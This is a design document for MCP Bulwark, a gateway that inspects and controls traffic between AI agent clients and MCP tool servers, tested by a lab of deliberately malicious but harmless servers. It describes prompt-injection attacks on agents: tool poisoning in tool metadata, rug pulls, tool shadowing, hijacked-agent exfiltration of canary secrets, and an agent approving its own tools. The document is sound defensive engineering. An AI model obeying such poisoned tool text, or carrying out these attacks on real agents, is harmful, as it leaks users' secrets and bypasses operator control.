# MCP Bulwark: Design Document

## Document control
| Field | Value |
|---|---|
| Status | **Approved on merge of design 03.** Design review 1 passed: [docs/reviews/design-review-1.md](docs/reviews/design-review-1.md). §8 is a v0.3 placeholder by design |
| Version | 0.13.14 |
| Last updated | 2026-12-05 |
| Idea brief | [IDEA.md](IDEA.md) |
| Reviewers | Staff security engineer, SRE, ML engineer (roles) |

### Change history
| Version | Date | Summary |
|---|---|---|
| 0.1 | 2026-11-25 | Initial skeleton with seeded architecture, flows, and threat model starters |
| 0.2 | 2026-11-26 | Lab-first roadmap: attack lab and baseline benchmark moved to M1; added FR-017/FR-018; spec backlog renumbered |
| 0.3 | 2026-11-26 | Moved to standalone repository; renamed to MCP Bulwark (CLI `bulwark`); decision 1 recorded as ADR-0001 |
| 0.4 | 2026-11-26 | (Superseded before merge) Evaluation-first draft with live-model benchmark |
| 0.5 | 2026-11-26 | Gateway with deterministic attack suite (ADR-0002, amends ADR-0001). Drafted §1–§3; renumbered FR/NFR; stdio-only v0.1; $0 and no-manual-testing constraints; updated §10, §12, §14, §15 |
| 0.6 | 2026-11-26 | Design 02: §4 architecture (v0.1 stdio, attack suite components, verify-before-call), §7 threat model (STRIDE, mitigations mapping, accepted risks); ADR-0003 Go, ADR-0004 OPA; MCP baseline 2026-07-28; FR-028…032, NFR-013…015; file-based sink |
| 0.7 | 2026-11-26 | Review fixes B1/B2: protocol handling rewritten for 2026-07-28 (no `initialize`, per-request `_meta`, `server/discover`, MRTR, `subscriptions/listen`) with 2025-11-25 compatibility; model-visible channel inventory (§4.5); whole-object tool fingerprints; FR-033…036; T-16…T-18; AR-8, AR-9; scenarios L-07, L-08 |
| 0.8 | 2026-11-26 | Review fixes S1–S10: verify-before-call re-scoped (stale-only); policies bound to server identity and declared argument roles; `ask` = deny in v0.1 (no terminal prompt); per-control attribution in the suite; FR-032 → FR-008; NFR-003/004/010/014 made automatable and non-flaky; OWASP/ATLAS mappings corrected; CI budget; specs merged 10 → 8 with a cut line (§12.1); lossless re-serialization; T-19, AR-10, AR-11; decisions 18–24 |
| 0.9 | 2026-11-26 | §1.3 `VERIFY:` items (a)–(e) resolved against the official 2026-07-28 changelog, schema, and stdio, MRTR, and `server/discover` pages (spec repository); SEP citation corrected; stdio rule "server MUST NOT write requests" and MRTR method scope added to FR-035, FR-036, and T-17; tool-change notification wording made exact |
| 0.10 | 2026-11-26 | Design 03: §5 detailed design, §6 interfaces (CLI, config, pin store, audit record, error responses, manifest), §9 operations, §10 CI workflows, §11 packaging and release; every remaining `VERIFY:` resolved against primary sources; repo made public (C-4, decisions 21 and 30); decisions 25–34; design review 1 |
| 0.11 | 2026-11-26 | Independent review of design 03: B1 fixed by the policy model "allow by pin, restrict with deny" (decision 35); MRTR checks on all three methods (S1, decision 36); JSON Pointer locations everywhere (S2); secret and MRTR blocks enforced by the gateway, independent of policy (S3); replay client wording (S4); re-check rate limit (S5, decision 37); requirement-to-test check (S6); nits N1–N5 |
| 0.11.1 | 2026-11-26 | Re-check nits: example restrictions keyed on server and declared argument role instead of tool name, plus a `roles-reviewed` rule so later-approved tools can't bypass them; `egress_url` row wording. Example policy run under OPA 1.22.4 with 8 unit tests; this found that inline `not x in {...}` did not fail closed, so checks now use named helper rules |
| 0.11.2 | 2026-11-26 | From the spec 001 review: configuration keys `analyzers.enabled` and `mrtr.mode` added to §6.3 (needed to enable one control per suite run, FR-004); §6.7 points to the full manifest format |
| 0.11.3 | 2026-11-26 | From the spec 002 review: error addressing for rejected messages (§6.6); `termsafe` defined by Unicode category (§4.2); AR-6 notes the one-second `fsync` window |
| 0.11.4 | 2026-11-26 | Spec 003: a pin-store change on disk also marks the tool view stale (§5.3) |
| 0.11.5 | 2026-11-27 | From the spec 003 review: `ttlMs` normalization, two-tier re-check rate limit with fail-closed when rate-limited, gateway-request timeout and pagination caps (§5.3, §6.3); `learn` never changes rejected pins. Re-check fix: the age threshold is never below `pin_recheck_min_age`, and pin-store changes use the 1 s event tier |
| 0.11.7 | 2026-11-27 | Spec 004: benign corpus is MCPTox's clean tools from the 42 permissively licensed servers (322); server-grouped split; Wilson intervals (§5.4). (0.11.6 was not used: spec 005's changes merged after this one, as 0.11.8) |
| 0.11.8 | 2026-11-27 | Spec 005: observation file separate from the pins file (§6.4); `tools` CLI flags with fingerprint-checked approval, and `approve --command` for a changed `command_digest` (§6.1); `arg_roles` come from configuration only and are no longer stored in pins (§5.6, §6.3, §6.4; decision 39) |
| 0.11.9 | 2026-11-27 | Spec 006: derived values are lists of objects with `null` for unparseable or absent values; no IDNA; policies type-checked against the input schema; a policy load error stops `wrap` in every mode; `-32011` for blocked MRTR retries on prompts and resources (§5.6, §6.6; decisions 40–42) |
| 0.11.10 | 2026-11-27 | Spec 007: secret rules copied from gitleaks at a pinned commit (§5.5); canary format fixed to the real AWS key alphabet (§6.7) |
| 0.11.11 | 2026-11-27 | Corpora are downloaded and hash-checked in CI, never committed (§5.4; decision 43, maintainer) |
| 0.13.0 | 2026-11-29 | Design 05 (v0.2 detailed design): §4.2 v0.2 packages, §5.11 `bulwark serve`, §5.12 taint tracker, §5.13 approval broker, §5.14 Streamable HTTP upstream, §5.15 audit anchors, §5.16 prompt and resource-template pinning, §6.1 CLI and §6.3 configuration additions, §10.3 scenarios L-09…L-13 (decisions 57–59) |
| 0.13.1 | 2026-11-29 | From spec 009 and its review (§5.11): URI template routing is RFC 6570 Level 1 only, and a URI no server matches is recorded as `aggregate:unknown_uri`; `resources/subscribe` is gone in 2026-07-28, so resource subscriptions go through the listen filter, which is split per server; acknowledgments merge per type and per URI owner; `completions` joins the capability union. L-11 lists four runs |
| 0.13.2 | 2026-11-29 | From spec 010 (§5.12): the taint check runs last in each server's chain, after policy; `taint` records go to the stream of the server that caused them, not `_gateway`; the L-09 "nothing labeled" run is now "only `read_note` labeled"; resource label patterns match per segment with a final `**`; taint blocks on `prompts/get` and `resources/read` use `-32011`; the broker runs the taint check before it prompts (§5.13) |
| 0.13.3 | 2026-11-30 | Spec 009 built and Done (§5.11): a URI routes only if exactly one server claims it, by listing or template, so an exact listing can't shadow another server's template (T-23, found in review); only acknowledged `list_changed` invalidates; `resources/updated` only for acknowledged URIs and their sub-resources; a restarted server that fails discover is stopped and retried |
| 0.13.11 | 2026-12-05 | Spec 012 built and Done (§5.14, §10.3): L-10 runs L-02's server over HTTP through `serve`, and its second run sends every row of the transport page's encoding table through an `x-mcp-header` argument of a benign `get_station` tool; the upstream token must be at least 16 characters and is masked in results even under `secrets.results: audit`; a `server/discover` result that doesn't list 2026-07-28 marks any server down (reason `revision`) |
| 0.13.12 | 2026-12-05 | Spec 013 built and Done (§5.15, §10.3): L-13 runs the four AC-9 cases (truncated, rewritten, missing, appended) as suite cells with `—` for `warn` and `serve`; `verify --anchor` opens each anchored file through an `os.Root` at `audit/` and refuses symbolic links, reporting them as `MISSING …: not a regular file` |
| 0.13.13 | 2026-12-05 | Spec 014 T1 (§6.4): the pin store is `schema_version: 2` with `prompts` and `resource_templates`; a version 1 file is upgraded on its next save and kept once as `.v1.bak` |
| 0.13.14 | 2026-12-05 | Spec 014 built and Done (§5.16, §10.3): prompts and resource templates are pinned per item; L-12 runs a prompt rug pull and a new poisoned template at both revisions and behind `serve` |
| 0.13.10 | 2026-11-30 | Spec 011 built and Done (§5.13, §10.3): L-11 is one LAB ONLY mail server with `send` and `send_confirm`, and its long-body run hides the attacker in `cc`, which sorts after `body` |
| 0.13.9 | 2026-11-30 | Spec 011 T7 (§10.3): L-11's `warn` cells expect the policy's own ask, because `warn` never prompts (decision 66) |
| 0.13.8 | 2026-11-30 | Spec 010 built and Done (§5.12): a response Bulwark can't attribute to a tracked call (unknown or evicted) adds both `private` and `untrusted`; a resource URI that may resolve differently from a plain split (dot segments, encoded separators, `\`) gets every pattern's labels plus the unlabeled default; an unmatched URI is recorded and warned. The latency gate now drives every `tools/call` through the whole chain, taint included (NFR-004); L-09's worked example uses its real servers (decision 65) |
| 0.13.7 | 2026-11-30 | From spec 014 (§5.16, §10.3): one pinning path over a kind table for tools, prompts and resource templates; templates keyed by `uriTemplate`; a `resources/read` is refused only when a hidden template claims the URI and no visible template or listed resource does; each kind's view goes stale on its own `list_changed`; L-12 adds a run for a new, unapproved template (decision 64) |
| 0.13.6 | 2026-11-30 | From spec 013 (§5.15): anchors are RFC 8785 lines, checked one by one, so checkpoints can be appended to one file; `checkpoint` syncs each file and anchors only complete lines; a deleted file reports `MISSING`; files created after the newest anchor have only the chain's protection. AR-6 and T-09 now name external anchors, not signed checkpoints (decision 63) |
| 0.13.5 | 2026-11-30 | From spec 012 (§5.14): the HTTP transport is a stdio-shaped adapter behind one `proxy.Run` option, not a new `Upstream` interface; a dropped listen stream ends the whole client listen instead of being reopened, and has no idle timeout; `url:` is for `serve` only; `Mcp-Param-*` comes from the server's own latest listing; the CI trace allows loopback sockets, tied per program (decisions 61, 62) |
| 0.13.4 | 2026-11-30 | From spec 011 (§5.13): the broker token has a fixed `bwk1.` prefix and an RFC 8785 payload, and a `bwk1.` retry is checked before the MRTR check; broker records go to the called server's stream, not `_gateway` (§5.11); L-11 has five runs (§10.3, M4) |
| 0.12.0 | 2026-11-29 | Design 04 (v0.2 scope and requirements): §1.2.1 v0.2 scope, FR-040…FR-043 made testable plus FR-047 (audit anchors) and FR-048 (prompt and resource pinning), NFR-007/NFR-014 amended for outbound HTTP to configured upstreams (ADR-0005), FR-002 lab HTTP servers on loopback, M4 exit criteria, spec backlog 009–014 (decisions 48–56). Architecture, threat model and detailed design for v0.2 follow in design 05 |
| 0.11.18 | 2026-11-29 | §11: the Windows pin store lock is `LockFileEx` (released on crash, so no stale-lock breaking), and its tests run on a Windows CI job |
| 0.11.17 | 2026-11-29 | Spec 007 built: gitleaks rules at the pinned commit (stripe restricted to `live`); requests denied, results redacted; base64 skipped only for image/audio `data` and resource `blob`. Specs 001–007 Done: all 57 suite cells live |
| 0.11.16 | 2026-11-29 | Spec 006 built: OPA v1.22.4 with the 11 nondeterministic built-ins removed (golden test), input schema checked at load (the root schema entry), `bulwark policy test`; the replay's `{{previous.text}}` passes a read result on, as a hijacked agent would (L-01 policy run) |
| 0.11.15 | 2026-11-29 | Spec 005 built: threat T-20 (self-approval by the agent, §7.4); `tools diff --command`; exit code 3 for `tools list` and refused approvals (§6.1); with no approved `command_digest`, the command row is `pending` and tools are judged on their own fingerprints, matching the gateway |
| 0.11.14 | 2026-11-29 | Spec 004 built: MCPTox pinned at `630121b`; held-out detection 84.8 %, high false positives 0 %; AdFin's repository is now unavailable (still excluded) |
| 0.11.13 | 2026-11-28 | Spec 003 built: a listing starts at a cursor-less `tools/list` request; a call with no view yet triggers a re-check; interceptors run on a per-message copy of the session (decisions 45–47) |
| 0.11.12 | 2026-11-28 | Spec 002 built: config validated by the typed strict loader (the published JSON Schema is for editors, kept in sync by a test); the NFR-004 gate is an in-process test instead of a separate `benchgate` tool (decision 44) |

> **How to use this document:** follow [docs/WORKFLOW.md](docs/WORKFLOW.md) Stage 1. Each section lists **Questions to resolve**. Work through them with Claude one section at a time, replace the seeded material with agreed content, and log decisions in §14.

---

## 1. Context and scope ✅

### 1.1 Background
The **Model Context Protocol (MCP)** is a JSON-RPC 2.0 protocol. Through it, an **MCP client** (inside an agent host such as an IDE, desktop assistant, or custom agent) discovers and invokes **tools**, **resources**, and **prompts** exposed by **MCP servers**. Servers run locally over **stdio** (as a subprocess) or remotely over **Streamable HTTP**. Everything a server says about its tools reaches the model's context, which makes the client–server boundary a security boundary that is rarely enforced.

MCP Bulwark is an **MCP-aware intermediary**. It acts as a server to the client and as a client to the upstream server, so it can inspect and control every message. It ships with an **attack suite** that proves each protection ([ADR-0002](docs/adr/0002-gateway-with-attack-suite.md)):

```mermaid
flowchart LR
  subgraph Suite["Attack suite (runs in CI)"]
    RC["Replay client<br/>(scripted hijacked agent)"]
    AS["Assertions + results table"]
    K[("Observation log<br/>(file)")]
  end
  subgraph Mode["Condition"]
    D["none (direct) · bulwark (warn) · bulwark (enforce)"]
  end
  subgraph Lab["lab/ (LAB ONLY)"]
    L["Malicious-but-harmless<br/>MCP servers L-01…L-08"]
  end
  RC <-->|"MCP over stdio"| D <-->|"MCP over stdio"| L
  L -. "exfiltration attempts" .-> K
  K --> AS
  RC --> AS
```

**Why no AI model is needed:** Bulwark never relies on the model behaving well. It inspects the server-supplied content that reaches the model, to the extent listed per channel in §4.5 (some channels are only analyzed and audited in v0.1), and it controls which calls get through. A scripted client that sends exactly what a hijacked agent would send tests those controls deterministically. How often real models get hijacked is covered by published research (for example MCPTox), which the docs cite.

### 1.2 Scope

| Area | In scope for v0.1 | Deferred |
|---|---|---|
| Transport | stdio | Streamable HTTP (v0.2) |
| Servers per gateway | One upstream server per gateway process | Multi-server aggregation with namespacing (v0.2) |
| Protocol revisions | **2026-07-28** (primary) and **2025-11-25** (compatibility); others rejected in `enforce` (FR-036) | Newer revisions as they ship |
| MCP features enforced | `tools/list`, `tools/call` (including MRTR retries), server metadata from `server/discover` or `initialize` (FR-033), tool-change notifications | Pinning and blocking for prompts and resources (v0.2) |
| MCP features analyzed and audited, not blocked | Prompts and resources (list metadata and contents), MRTR input requests (FR-034) | Policy enforcement (v0.2) |
| Server-initiated requests (2025-11-25 only: sampling, elicitation, roots) | **Passed through and audited, not enforced** | Policy enforcement (v0.2+); deprecated or replaced by MRTR in 2026-07-28 |
| Testing | Deterministic replay scenarios + detection corpora, all in CI | Optional "bring your own model" live mode (later) |
| Session-level defenses | Per-call policy only | Taint tracking (v0.2) |

#### 1.2.1 v0.2 scope (M4)
v0.2 keeps Bulwark a **local process the client starts over stdio**. What changes is what sits behind it.

| Area | v0.2 | Still deferred |
|---|---|---|
| Upstream transports | stdio **and Streamable HTTP (2026-07-28 only)**, outbound to URLs in the configuration (FR-040, ADR-0005) | Streamable HTTP under 2025-11-25 (sessions, GET streams, server requests on SSE); the deprecated HTTP+SSE transport |
| Client-facing transport | stdio | Bulwark as an HTTP server (a listener): v0.3 or later |
| Upstream auth | A static bearer token per server, read from an environment variable or a file (FR-040) | OAuth 2.1 authorization flows |
| Servers per gateway | **Many**, from the configuration, each with its own identity, pin store and audit stream, exposed under a namespace (FR-041) | Dynamic server discovery |
| Session-level defenses | **Taint tracking** across every server in the gateway (FR-042) | Information-flow tracking at value level (CaMeL-style) |
| `ask` decisions | **Approval broker**: an MRTR elicitation the client shows to the user (FR-043); `ask` stays deny for clients that can't elicit | Out-of-band approval channels (chat, mobile) |
| Prompts and resources | **Pinned and blocked** like tools (FR-048) | Policy on resource contents |
| Audit log | **External anchors**: checkpoints the operator stores elsewhere, which make truncation and rewrites detectable (FR-047, AR-6) | Remote anchoring services |

### 1.3 Target protocol revision
v0.1 targets MCP specification revision **2026-07-28**, the latest at the time of drafting, supported by the official Go SDK v1.7.0 (ADR-0003). It also supports **2025-11-25** for compatibility, because clients and servers in the field will speak it for some time. Bulwark is **revision-aware but not a translator**: it forwards each message in the revision the sender used and applies the same controls in both.

What changed in 2026-07-28 that matters to Bulwark. Source: the official changelog, `schema.ts`, and the stdio transport, MRTR, and `server/discover` pages for revision 2026-07-28 in the specification repository (github.com/modelcontextprotocol/modelcontextprotocol, `main`, read 2026-11-26).

| Area | 2025-11-25 | 2026-07-28 | Bulwark impact |
|---|---|---|---|
| Handshake | `initialize` / `initialized`; version negotiated once | Handshake **removed** (SEP-2575). Each request carries `io.modelcontextprotocol/protocolVersion` and `io.modelcontextprotocol/clientCapabilities` in `_meta`, and SHOULD carry `io.modelcontextprotocol/clientInfo`. A version mismatch returns `UnsupportedProtocolVersionError` (code -32022). (SEP-2567 is the separate removal of HTTP sessions.) | The revision is determined **per message**, not per connection (FR-036) |
| Server metadata | `InitializeResult`: `serverInfo`, `capabilities`, `instructions` | `server/discover` result (`DiscoverResult`): `supportedVersions`, `capabilities`, optional `instructions`, plus required `ttlMs` and `cacheScope`. Servers SHOULD put `io.modelcontextprotocol/serverInfo` in each result's `_meta`. Servers MUST implement it; clients MAY call it first or use it as a backward-compatibility probe on stdio. `instructions` appears nowhere else in the 2026-07-28 schema | Server metadata is pinned and analyzed from either source (FR-033) |
| Server-to-client requests | `sampling/createMessage`, `elicitation/create`, `roots/list` | Replaced by **Multi Round-Trip Requests (MRTR)** (SEP-2322). On stdio the server **MUST NOT** write JSON-RPC requests to stdout. Instead it returns an `InputRequiredResult` (`resultType: "input_required"`) with an `inputRequests` map (server-assigned keys; values are `ElicitRequest`, `CreateMessageRequest`, or `ListRootsRequest`) and/or an opaque `requestState`. The client retries the original request **with a new JSON-RPC `id`**, carrying `inputResponses` under the same keys and echoing `requestState` unchanged. Only `tools/call`, `prompts/get`, and `resources/read` may return `input_required`. Roots, Sampling, and Logging are deprecated (SEP-2577), with a minimum 12-month window | MRTR input requests are analyzed and audited; the retry is a new `tools/call` through the full pipeline (FR-034, FR-035) |
| Change notifications | `notifications/tools/list_changed` | Same method name (`notifications/tools/list_changed`), but delivered **only** if the client opened `subscriptions/listen` with the `toolsListChanged` filter; tagged with `io.modelcontextprotocol/subscriptionId` (the listen request's `id`) | Both forms invalidate Bulwark's cached tool view (§4.4). A client that never subscribes gets no notification, so Bulwark relies on `ttlMs` and max-age re-checks (FR-030) |
| List caching | — | `ttlMs` and `cacheScope` required on `server/discover`, `tools/list`, `prompts/list`, `resources/list`, `resources/read`, and `resources/templates/list` (SEP-2549) | Recorded; used by the pin re-check schedule (design 03) |
| Removed methods | `ping`, `logging/setLevel`, `notifications/roots/list_changed` | Removed. Log level is set per request with `io.modelcontextprotocol/logLevel` in `_meta`; servers MUST NOT send `notifications/message` for requests without it (SEP-2575) | Under 2026-07-28 these methods are unknown and handled like any unknown method |

**Stdio framing is unchanged in 2026-07-28:** one newline-delimited JSON-RPC message per line, no embedded newlines; nothing but valid MCP messages on stdout; stderr is free-form logging. On stdio, all messages share one channel: responses (correlated by `id`), notifications tied to an in-flight request (`notifications/progress`, `notifications/message`), and notifications for an active `subscriptions/listen` (correlated by `io.modelcontextprotocol/subscriptionId`). A dual-revision client SHOULD probe with `server/discover` first and fall back to `initialize` only on a non-modern error or a timeout. Compatibility testing needs no SDK version pin: the replay client sends raw JSON-RPC (§5.9), and a Go SDK v1.7.0 server answers a legacy `initialize` at the client's version when it is supported and older than 2026-07-28 (`negotiatedVersion`, `mcp/shared.go` at tag v1.7.0).

### 1.4 Glossary
| Term | Definition |
|---|---|
| Tool definition | The **entire tool object** as returned by `tools/list` (for example `name`, `title`, `description`, `inputSchema`, `outputSchema`, `annotations`, `icons`, `_meta`, and any field a later revision adds) |
| Server metadata | `instructions`, server info (name, title, version, and other descriptive fields), and capabilities, from `server/discover` (2026-07-28) or `initialize` (2025-11-25) |
| Fingerprint | SHA-256 over the canonicalized (RFC 8785 JCS) tool definition or server metadata. Every field counts unless named in an explicit, audited exclude list (empty by default), so unknown fields cannot slip past pinning |
| Model-visible channel | Any server-supplied content that can reach the model or the user, such as tool definitions, server instructions, prompts, resources, results, and MRTR input requests (§4.5) |
| MRTR | Multi Round-Trip Requests (2026-07-28): a server answers a call with `resultType: "input_required"`, and the client retries the call with `inputResponses` |
| Pinning | Recording an approved fingerprint and alerting on or blocking any difference |
| Rug pull | A tool definition that changes after approval |
| Tool poisoning | Instructions aimed at the model hidden in tool metadata |
| Tool shadowing | A tool whose description manipulates how the agent uses *another* tool |
| Scenario | A lab server plus a replay script and expected outcomes per condition |
| Replay client | A scripted MCP client that sends the messages a hijacked agent would send. No AI model involved |
| Condition | How the replay client reaches the lab server: `none` (direct), `bulwark-warn`, or `bulwark-enforce` |
| Canary | A fake secret planted in the lab. If it reaches the sink, data was exfiltrated |
| Sink | The **observation log**: a local file where lab servers record tool calls and "exfiltrated" canaries. No network involved (§4.2) |
| Observables | What each scenario checks: `poison_delivered` (malicious text reached the client), `forbidden_call_executed` (the upstream server ran a call it shouldn't have), `canary_exfiltrated` (a canary reached the sink) |
| Detection corpus | A set of tool definitions (poisoned or benign) used to measure analyzer detection and false-positive rates |

---

## 2. Requirements ✅

Requirement IDs: **FR-001…FR-019 attack suite and evaluation**, **FR-020…FR-039 Gateway v0.1**, **FR-040+ later**.

### 2.1 Functional requirements

**Attack suite and evaluation**
| ID | Requirement | Priority | Source |
|---|---|---|---|
| FR-001 | The suite shall provide scenarios L-01…L-08 (§10.3) as stdio MCP servers in `lab/`. Each has a manifest declaring ID, technique, OWASP/ATLAS mapping, replay script, and expected observables per condition. | MVP | G5 |
| FR-002 | Lab servers shall use canary secrets only, record "exfiltration" only to the local observation log, and make no network connections at all. *v0.2:* a lab server on Streamable HTTP listens on a loopback address only, on a port the runner assigns, and still makes no outbound connections. | MVP | G5 |
| FR-003 | The replay client shall execute a scenario's replay script under a given protocol revision and record every message sent and received. Steps: for 2026-07-28, optional `server/discover`, then per-request `_meta`, `tools/list`, `tools/call` with given arguments, MRTR retries with scripted `inputResponses`, and waits on `subscriptions/listen`; for 2025-11-25, `initialize`/`initialized` first and `notifications/tools/list_changed` for waits. | MVP | G5 |
| FR-004 | For each scenario, the suite shall assert the expected observables under each condition. The attack must **succeed under `none`**, proving the scenario is real; be **detected under `bulwark-warn`** (the expected finding is in the audit log); and be **blocked under `bulwark-enforce`** (no attack observable is true). The manifest names the **control(s) expected to fire** (policy or analyzer IDs), and the suite asserts from the audit log that exactly those fired. When a scenario lists several controls, it runs once per control with only that control enabled, so each control is shown to stop the attack on its own. | MVP | G5 |
| FR-005 | CI shall run the suite on every PR and publish a results table (scenario × condition) in the job summary. A failing assertion fails the build. | MVP | G5 |
| FR-006 | An analyzer corpus test shall report detection rate on poisoned tool definitions (MCPTox subset: benchmark materials licensed CC BY 4.0 at github.com/zhiqiangwang4/MCPTox-Benchmark, reused with attribution; plus the lab's own payloads) and false-positive rate on benign tool definitions from real open-source MCP servers. | MVP | G2, G5 |
| FR-007 | A one-command demo (`make demo` or a container image) shall run selected scenarios with and without Bulwark and print the results table, with no setup beyond Docker or the release binary. | MVP | G6 |
| FR-008 | The `bulwark-lab` binary shall refuse to start unless `BULWARK_LAB=1` is set, and shall print a `LAB ONLY` banner to stderr on start. | MVP | G5 (T-L2) |

**Bulwark Gateway (v0.1, stdio)**
| ID | Requirement | Priority | Source |
|---|---|---|---|
| FR-020 | Gateway shall wrap one upstream stdio server command and proxy all MCP messages between client and server transparently when no policy applies. | MVP | G1 |
| FR-021 | Gateway shall fingerprint every tool definition (the whole tool object, minus an explicit exclude list that is empty by default and recorded in the pin store) and compare it to the pin store. New or changed tools are handled by mode: `learn` (pin automatically), `warn` (forward and alert), `enforce` (hide the tool from the client until approved). | MVP | G2 |
| FR-022 | Gateway shall run static analyzers on tool definitions and record findings with severities. At minimum: hidden Unicode, model-directed instructions, cross-tool references, and side-channel schema parameters. In `enforce` mode, tools with high-severity findings are hidden until approved. | MVP | G2 |
| FR-023 | Gateway shall evaluate a policy for every `tools/call` and enforce `allow` or `deny`. In v0.1, `ask` is treated as `deny`: the error tells the agent that approval is required, and an `approval_required` audit record names the policy ID so the operator can adjust policy or approve the tool with the CLI. v0.1 shows no interactive prompts; per-call approval comes with the approval broker (FR-043). | MVP | G3 |
| FR-024 | Policies shall be able to constrain arguments: path prefixes, URL/domain allowlists, and regex patterns. Because tool names and argument meanings are chosen by the (untrusted) server, the decision input shall identify the **server** (configured server ID plus command digest) and the tool's **pin status**. Derived attributes (cleaned path, URL scheme and host) are computed only for arguments whose **role** (`fs_path`, `egress_url`, `recipient`, …) is declared in configuration; role mappings are stored with the tool's pin, and changing them is audited. | MVP | G3 |
| FR-025 | Gateway shall detect secrets (pattern based in v0.1; entropy-based detection is deferred to cut false positives and scope) in tool arguments, MRTR `inputResponses`, and results (`content`, `structuredContent`, upstream error messages, and resource contents), and redact them according to configuration. | MVP | G3 |
| FR-026 | Gateway shall write an audit record for every decision, chained with SHA-256 hashes so that any modification or deletion is detectable. | MVP | G4 |
| FR-027 | The CLI shall support: `wrap`, `tools list/diff/approve/reject`, `policy test`, and `audit verify/tail`. | MVP | G1–G4 |
| FR-028 | Gateway shall parse every message strictly: reject duplicate object keys, invalid UTF-8, `\u` escapes that encode lone UTF-16 surrogates, and messages over the size or depth limits. It shall forward the **re-serialized form it inspected**, never the original bytes. Re-serialization shall be **lossless**: numbers are kept exactly as written (never converted to floating point, so integers above 2^53 survive), and unknown fields are kept. A property test and a fuzz target check that parse → serialize → parse yields an identical message. | MVP | G2 (T-01) |
| FR-029 | Every CLI output that includes untrusted text (tool definitions, diffs, prompts, audit fields) shall neutralize control characters, ANSI escapes, and bidi controls. | MVP | G2 (T-11) |
| FR-030 | In `enforce` mode, before forwarding a `tools/call`, Gateway shall confirm the called tool's last-seen definition matches its approved pin. It shall re-fetch `tools/list` itself when its view is stale: after a tool-change notification, when the server's `ttlMs` hint has expired, or when the view is older than `pin_recheck_max_age` (default 300 s). Setting `pin_recheck_max_age: 0` and `pin_recheck_min_age: 0` re-checks before every call (opt-in). Otherwise re-checks are rate-limited by `pin_recheck_min_age` (default 30 s), so a server cannot force a re-check before every call. | MVP | G2 (M-2) |
| FR-031 | Gateway shall track outstanding request IDs (client-to-server always; server-to-client too under 2025-11-25), use a reserved ID namespace for its own requests (never forwarded), and drop and audit responses that match no outstanding request. | MVP | G2 (T-04) |
| FR-033 | Gateway shall fingerprint, pin, and analyze **server metadata** (`instructions`, server info, capabilities) from `server/discover` (2026-07-28) or `initialize` (2025-11-25). In `enforce` mode, unapproved or changed metadata, or metadata with high-severity findings, has `instructions` and other free-text descriptive fields removed before forwarding until approved (name and version are kept). | MVP | G2 (M-8, B2) |
| FR-034 | Gateway shall run the FR-022 analyzers on prompts (`prompts/list` metadata and `prompts/get` messages), resources (`resources/list` and template metadata), and MRTR input requests, and audit the findings. v0.1 does not block or pin these (AR-8). | MVP | G2 (M-8, M-9) |
| FR-035 | Gateway shall check every MRTR retry, meaning a `tools/call`, `prompts/get`, or `resources/read` carrying `inputResponses` or `requestState`. The retry has a new JSON-RPC `id` (MRTR rule), so Bulwark matches it to the earlier `input_required` result by server, method, target, and `requestState` (§5.7). `requestState` is forwarded byte-for-byte and never inspected or modified. Before policy, and independent of it, the gateway checks the retry: secrets in `inputResponses` (`secrets:<rule>`), keys the server never requested (`mrtr:unsolicited_response`), and retries with no match (`mrtr:unmatched_retry`). In `enforce` mode each of these blocks the retry. A `tools/call` retry then goes through the full `tools/call` pipeline (pin check, policy with the input responses in the decision input). | MVP | G3 (M-9, T-16) |
| FR-036 | Gateway shall determine each message's protocol revision (per request under 2026-07-28; from the negotiated version under 2025-11-25), apply the same controls under both supported revisions, and record the revision in the audit log. Messages in an unsupported or unrecognizable revision are rejected in `enforce` mode and forwarded with an audit record in `learn` and `warn` modes. Under 2026-07-28, a JSON-RPC **request** from the server on stdout, or an `input_required` result on any method other than `tools/call`, `prompts/get`, or `resources/read`, is a protocol violation: blocked in `enforce`, audited in all modes. | MVP | G2 (T-17) |

**v0.2 (M4)**
| ID | Requirement | Priority | Source |
|---|---|---|---|
| FR-040 | Gateway shall reach an upstream server over **Streamable HTTP, revision 2026-07-28**, at a URL from the configuration: one POST per client request, a JSON or SSE response, and a long-lived `subscriptions/listen` stream. A client `notifications/cancelled` for a request routed to an HTTP upstream is **not** POSTed: Bulwark closes that request's response stream, which is the cancellation signal on this transport. It sends the request metadata headers (`MCP-Protocol-Version`, `Mcp-Method`, `Mcp-Name`, `Mcp-Param-*` from `x-mcp-header`) derived from the **body it forwards**, never copied from elsewhere, and encodes `Mcp-Name` and `Mcp-Param-*` values with the transport page's Base64 sentinel (`=?base64?…?=`) whenever a value has non-ASCII or control characters, leading or trailing whitespace, or matches the sentinel pattern. It drops a tool whose `x-mcp-header` annotations are invalid (as the transport page requires of clients), and applies every v0.1 control to HTTP upstreams exactly as to stdio ones. Only `https` URLs are accepted, except `http` to a loopback IP literal (`127.0.0.0/8` or `::1`, never a name such as `localhost`); certificates are always verified against the system roots (there is no option to skip verification), and redirects are not followed. Each response is held to NFR-013's limits per SSE event and per response, with connect, read and idle timeouts, and the `subscriptions/listen` stream to the notification-rate limit. An optional bearer token is read from an environment variable or a file named in the configuration, sent only to that server's origin, and never written to the audit log or to stderr. A 2025-11-25-only HTTP server is refused at startup in `enforce` and audited in `learn` and `warn`. | Should | G1 (T-21, T-22, T-25) |
| FR-041 | Gateway shall serve **several upstream servers** from one configuration, presented to the client as one stdio MCP server. Each server keeps its own ID, pin store, audit stream and mode. Tools and prompts are exposed as `<server_id>__<name>`. A server ID may not contain `__`, start with `_` (reserved for Bulwark's own streams, such as `_gateway`) or end in `_`, so the first `__` in an exposed name always ends the server ID (otherwise server `a_` with tool `x` and server `a` with tool `_x` would both be `a___x`). An exposed name longer than 128 characters, the tool-name length the 2026-07-28 tools page recommends, is hidden and audited; resource URIs are passed through, and a URI claimed by two servers is refused. A call is routed by its namespace prefix only, never by the bare name. A server that fails to start or to answer is reported to the client in its tools' absence and in the audit log; the others keep working. | Should | G3 (T-23) |
